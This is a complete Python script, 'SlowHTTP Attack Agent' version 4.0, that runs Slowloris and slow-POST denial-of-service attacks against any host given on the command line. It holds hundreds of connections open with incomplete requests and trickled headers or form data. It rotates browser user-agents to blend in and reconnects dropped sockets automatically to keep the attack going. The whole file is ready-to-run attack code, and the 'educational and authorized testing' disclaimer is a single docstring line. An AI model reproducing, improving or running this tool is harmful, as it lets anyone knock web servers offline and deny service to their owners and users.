#!/usr/bin/env python3
"""
SlowHTTP Attack Agent - Enhanced Edition
Version: 4.0
For educational and authorized testing purposes only
"""

import socket
import random
import time
import sys
import argparse
import ssl
import os
import signal
import threading
import json
import traceback
import logging
from urllib.parse import urlparse
from datetime import datetime

VERSION = "4.0"

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler(f"agent_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log"),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger("SlowHTTP-Agent")

class SlowHTTPAttacker:
    """Enhanced SlowHTTP Attacker with improved error handling and auto-recovery"""
    
    def __init__(self, target, port=80, use_ssl=False, user_agent=None, path="/", persistent_mode=True):
        self.target = target
        self.port = port
        self.use_ssl = use_ssl
        self.path = path
        self.running = False
        self.connections = []
        self.lock = threading.Lock()
        self.persistent_mode = persistent_mode
        
        # Statistics
        self.stats = {
            "connections_active": 0,
            "packets_sent": 0,
            "bytes_sent": 0,
            "error_count": 0,
            "response_codes": {},
            "total_connections": 0,
            "total_reconnections": 0,
            "start_time": time.time(),
            "last_update": time.time()
        }
        
        # Connection configuration
        self.connection_timeout = 10
        self.retry_delay = 1
        self.max_retry_attempts = 3
        self.health_check_interval = 30
        
        # User agent
        if not user_agent:
            user_agents = [
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
                "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36",
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:90.0) Gecko/20100101 Firefox/90.0",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 11.5; rv:90.0) Gecko/20100101 Firefox/90.0",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 11_5_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.2 Safari/605.1.15"
            ]
            self.user_agent = random.choice(user_agents)
        else:
            self.user_agent = user_agent
        
        logger.info(f"Initialized SlowHTTP Attacker v{VERSION}")
        logger.info(f"Target: {self.target}:{self.port} (SSL: {self.use_ssl})")
    
    def _create_socket_with_retry(self, retry_count=0):
        """Create and connect socket with retry mechanism"""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(self.connection_timeout)
            s.connect((self.target, self.port))
            
            if self.use_ssl:
                context = ssl.create_default_context()
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
                s = context.wrap_socket(s, server_hostname=self.target)
            
            return s
            
        except (socket.timeout, socket.error, ssl.SSLError) as e:
            if retry_count < self.max_retry_attempts:
                logger.warning(f"Connection attempt {retry_count + 1}/{self.max_retry_attempts} failed: {str(e)}")
                time.sleep(self.retry_delay * (retry_count + 1))  # Exponential backoff
                return self._create_socket_with_retry(retry_count + 1)
            else:
                logger.error(f"Failed to connect after {self.max_retry_attempts} attempts")
                return None
                
        except Exception as e:
            logger.error(f"Unexpected error creating socket: {str(e)}")
            return None
    
    def _check_socket_health(self, s):
        """Check if socket is still alive"""
        try:
            # Try to send empty data to check connection
            s.send(b'')
            return True
        except:
            return False
    
    def _recreate_connection(self, attack_type="slowloris"):
        """Recreate a failed connection"""
        try:
            s = self._create_socket_with_retry()
            if s is None:
                return None
            
            # Send initial request based on attack type
            if attack_type == "slowloris":
                request = f"GET {self.path} HTTP/1.1\r\n"
                request += f"Host: {self.target}\r\n"
                request += f"User-Agent: {self.user_agent}\r\n"
                request += "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
                request += "Accept-Language: en-US,en;q=0.5\r\n"
                request += "Accept-Encoding: gzip, deflate\r\n"
                request += "Connection: keep-alive\r\n"
                
                s.send(request.encode())
                
                with self.lock:
                    self.stats["bytes_sent"] += len(request)
                    self.stats["total_reconnections"] += 1
                
            elif attack_type == "slow_post":
                content_length = random.randint(1000000, 10000000)
                request = f"POST {self.path} HTTP/1.1\r\n"
                request += f"Host: {self.target}\r\n"
                request += f"User-Agent: {self.user_agent}\r\n"
                request += f"Content-Length: {content_length}\r\n"
                request += "Content-Type: application/x-www-form-urlencoded\r\n"
                request += "Connection: keep-alive\r\n\r\n"
                
                s.send(request.encode())
                
                with self.lock:
                    self.stats["bytes_sent"] += len(request)
                    self.stats["total_reconnections"] += 1
            
            return s
            
        except Exception as e:
            logger.error(f"Error recreating connection: {str(e)}")
            return None
    
    def slowloris_attack(self, num_connections, delay, duration):
        """Slowloris attack with enhanced error handling"""
        self.running = True
        logger.info(f"Starting Slowloris attack: {num_connections} connections, {delay}s delay, {duration}s duration")
        
        # Signal handler for graceful shutdown
        def signal_handler(sig, frame):
            logger.info("Received interrupt signal, stopping attack...")
            self.running = False
        
        signal.signal(signal.SIGINT, signal_handler)
        signal.signal(signal.SIGTERM, signal_handler)
        
        # Create initial connections
        logger.info("Creating initial connections...")
        for i in range(num_connections):
            if not self.running:
                break
            
            try:
                s = self._create_socket_with_retry()
                if s:
                    # Send initial incomplete request
                    request = f"GET {self.path} HTTP/1.1\r\n"
                    request += f"Host: {self.target}\r\n"
                    request += f"User-Agent: {self.user_agent}\r\n"
                    request += "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
                    request += "Accept-Language: en-US,en;q=0.5\r\n"
                    request += "Accept-Encoding: gzip, deflate\r\n"
                    request += "Connection: keep-alive\r\n"
                    
                    s.send(request.encode())
                    self.connections.append(s)
                    
                    with self.lock:
                        self.stats["connections_active"] += 1
                        self.stats["total_connections"] += 1
                        self.stats["bytes_sent"] += len(request)
                    
                    if (i + 1) % 10 == 0:
                        logger.info(f"Created {i + 1}/{num_connections} connections")
                
            except Exception as e:
                logger.error(f"Error creating connection {i}: {str(e)}")
                with self.lock:
                    self.stats["error_count"] += 1
        
        logger.info(f"Initial connections created: {len(self.connections)}")
        
        # Main attack loop
        end_time = time.time() + duration
        last_health_check = time.time()
        
        while time.time() < end_time and self.running:
            try:
                # Health check and reconnection
                if time.time() - last_health_check > self.health_check_interval:
                    logger.info("Performing health check...")
                    dead_connections = []
                    
                    for s in self.connections:
                        if not self._check_socket_health(s):
                            dead_connections.append(s)
                    
                    # Remove dead connections
                    for s in dead_connections:
                        try:
                            s.close()
                        except:
                            pass
                        self.connections.remove(s)
                        
                        with self.lock:
                            self.stats["connections_active"] -= 1
                    
                    # Recreate connections
                    if dead_connections:
                        logger.info(f"Recreating {len(dead_connections)} dead connections...")
                        for _ in range(len(dead_connections)):
                            new_socket = self._recreate_connection("slowloris")
                            if new_socket:
                                self.connections.append(new_socket)
                                with self.lock:
                                    self.stats["connections_active"] += 1
                    
                    last_health_check = time.time()
                
                # Send keep-alive headers
                for s in self.connections[:]:  # Use slice to avoid modification during iteration
                    try:
                        header = f"X-a: {random.randint(1, 5000)}\r\n"
                        s.send(header.encode())
                        
                        with self.lock:
                            self.stats["packets_sent"] += 1
                            self.stats["bytes_sent"] += len(header)
                            self.stats["last_update"] = time.time()
                        
                    except Exception as e:
                        # Connection failed, try to recreate
                        try:
                            s.close()
                        except:
                            pass
                        
                        self.connections.remove(s)
                        
                        with self.lock:
                            self.stats["connections_active"] -= 1
                            self.stats["error_count"] += 1
                        
                        # Recreate connection if persistent mode
                        if self.persistent_mode:
                            new_socket = self._recreate_connection("slowloris")
                            if new_socket:
                                self.connections.append(new_socket)
                                with self.lock:
                                    self.stats["connections_active"] += 1
                
                # Print stats periodically
                if int(time.time()) % 10 == 0:
                    self._print_stats()
                
                # Sleep before next round
                time.sleep(delay)
                
            except KeyboardInterrupt:
                logger.info("Keyboard interrupt received")
                break
            except Exception as e:
                logger.error(f"Error in main loop: {str(e)}")
                logger.error(traceback.format_exc())
                time.sleep(1)
        
        # Cleanup
        logger.info("Cleaning up connections...")
        self.stop_attack()
        logger.info("Attack completed")
    
    def slow_post_attack(self, num_connections, delay, duration):
        """Slow POST attack with enhanced error handling"""
        self.running = True
        logger.info(f"Starting Slow POST attack: {num_connections} connections, {delay}s delay, {duration}s duration")
        
        # Signal handler
        def signal_handler(sig, frame):
            logger.info("Received interrupt signal, stopping attack...")
            self.running = False
        
        signal.signal(signal.SIGINT, signal_handler)
        signal.signal(signal.SIGTERM, signal_handler)
        
        # Create initial connections
        logger.info("Creating initial POST connections...")
        for i in range(num_connections):
            if not self.running:
                break
            
            try:
                s = self._create_socket_with_retry()
                if s:
                    content_length = random.randint(1000000, 10000000)
                    request = f"POST {self.path} HTTP/1.1\r\n"
                    request += f"Host: {self.target}\r\n"
                    request += f"User-Agent: {self.user_agent}\r\n"
                    request += f"Content-Length: {content_length}\r\n"
                    request += "Content-Type: application/x-www-form-urlencoded\r\n"
                    request += "Connection: keep-alive\r\n\r\n"
                    
                    s.send(request.encode())
                    self.connections.append(s)
                    
                    with self.lock:
                        self.stats["connections_active"] += 1
                        self.stats["total_connections"] += 1
                        self.stats["bytes_sent"] += len(request)
                    
                    if (i + 1) % 10 == 0:
                        logger.info(f"Created {i + 1}/{num_connections} POST connections")
                
            except Exception as e:
                logger.error(f"Error creating POST connection {i}: {str(e)}")
                with self.lock:
                    self.stats["error_count"] += 1
        
        logger.info(f"Initial POST connections created: {len(self.connections)}")
        
        # Main attack loop
        end_time = time.time() + duration
        last_health_check = time.time()
        
        while time.time() < end_time and self.running:
            try:
                # Health check
                if time.time() - last_health_check > self.health_check_interval:
                    logger.info("Performing health check...")
                    dead_connections = []
                    
                    for s in self.connections:
                        if not self._check_socket_health(s):
                            dead_connections.append(s)
                    
                    for s in dead_connections:
                        try:
                            s.close()
                        except:
                            pass
                        self.connections.remove(s)
                        with self.lock:
                            self.stats["connections_active"] -= 1
                    
                    if dead_connections:
                        logger.info(f"Recreating {len(dead_connections)} dead connections...")
                        for _ in range(len(dead_connections)):
                            new_socket = self._recreate_connection("slow_post")
                            if new_socket:
                                self.connections.append(new_socket)
                                with self.lock:
                                    self.stats["connections_active"] += 1
                    
                    last_health_check = time.time()
                
                # Send partial POST data
                for s in self.connections[:]:
                    try:
                        data = f"field{random.randint(1, 1000)}=value{random.randint(1, 1000)}&"
                        s.send(data.encode())
                        
                        with self.lock:
                            self.stats["packets_sent"] += 1
                            self.stats["bytes_sent"] += len(data)
                            self.stats["last_update"] = time.time()
                        
                    except Exception as e:
                        try:
                            s.close()
                        except:
                            pass
                        
                        self.connections.remove(s)
                        with self.lock:
                            self.stats["connections_active"] -= 1
                            self.stats["error_count"] += 1
                        
                        if self.persistent_mode:
                            new_socket = self._recreate_connection("slow_post")
                            if new_socket:
                                self.connections.append(new_socket)
                                with self.lock:
                                    self.stats["connections_active"] += 1
                
                # Print stats
                if int(time.time()) % 10 == 0:
                    self._print_stats()
                
                time.sleep(delay)
                
            except KeyboardInterrupt:
                logger.info("Keyboard interrupt received")
                break
            except Exception as e:
                logger.error(f"Error in main loop: {str(e)}")
                time.sleep(1)
        
        logger.info("Cleaning up connections...")
        self.stop_attack()
        logger.info("Attack completed")
    
    def _print_stats(self):
        """Print current statistics"""
        with self.lock:
            uptime = time.time() - self.stats["start_time"]
            logger.info(f"Stats - Active: {self.stats['connections_active']}, "
                       f"Packets: {self.stats['packets_sent']}, "
                       f"Bytes: {self.stats['bytes_sent']}, "
                       f"Errors: {self.stats['error_count']}, "
                       f"Uptime: {int(uptime)}s")
    
    def get_stats(self):
        """Get current statistics"""
        with self.lock:
            return self.stats.copy()
    
    def stop_attack(self):
        """Stop the attack and clean up"""
        self.running = False
        logger.info("Stopping attack and closing connections...")
        
        for s in self.connections:
            try:
                s.close()
            except:
                pass
        
        self.connections = []
        
        with self.lock:
            self.stats["connections_active"] = 0
        
        logger.info("Attack stopped successfully")

def main():
    parser = argparse.ArgumentParser(description=f"SlowHTTP Attack Agent v{VERSION}")
    parser.add_argument("--target", required=True, help="Target hostname or IP")
    parser.add_argument("--port", type=int, default=80, help="Target port (default: 80)")
    parser.add_argument("--ssl", action="store_true", help="Use SSL/TLS")
    parser.add_argument("--path", default="/", help="Target path (default: /)")
    parser.add_argument("--attack-type", choices=["slowloris", "slow_post"], 
                       default="slowloris", help="Attack type (default: slowloris)")
    parser.add_argument("--connections", type=int, default=150, 
                       help="Number of connections (default: 150)")
    parser.add_argument("--delay", type=float, default=15, 
                       help="Delay between packets in seconds (default: 15)")
    parser.add_argument("--duration", type=int, default=300, 
                       help="Attack duration in seconds (default: 300)")
    parser.add_argument("--no-persistent", action="store_true", 
                       help="Disable persistent mode (no auto-reconnect)")
    parser.add_argument("--version", action="store_true", help="Show version and exit")
    
    args = parser.parse_args()
    
    if args.version:
        print(f"SlowHTTP Attack Agent v{VERSION}")
        sys.exit(0)
    
    # Parse URL if full URL is provided
    if args.target.startswith(("http://", "https://")):
        parsed_url = urlparse(args.target)
        target_host = parsed_url.netloc
        use_ssl = args.target.startswith("https://")
        path = parsed_url.path if parsed_url.path else "/"
        port = parsed_url.port or (443 if use_ssl else 80)
    else:
        target_host = args.target
        use_ssl = args.ssl
        path = args.path
        port = args.port
    
    # Create attacker
    persistent_mode = not args.no_persistent
    attacker = SlowHTTPAttacker(
        target_host, 
        port, 
        use_ssl, 
        path=path,
        persistent_mode=persistent_mode
    )
    
    try:
        # Launch attack
        if args.attack_type == "slowloris":
            attacker.slowloris_attack(args.connections, args.delay, args.duration)
        elif args.attack_type == "slow_post":
            attacker.slow_post_attack(args.connections, args.delay, args.duration)
        
        # Print final stats
        final_stats = attacker.get_stats()
        logger.info("Final Statistics:")
        logger.info(json.dumps(final_stats, indent=2))
        
    except KeyboardInterrupt:
        logger.info("Interrupted by user")
        attacker.stop_attack()
    except Exception as e:
        logger.error(f"Fatal error: {str(e)}")
        logger.error(traceback.format_exc())
        attacker.stop_attack()
        sys.exit(1)

if __name__ == "__main__":
    main()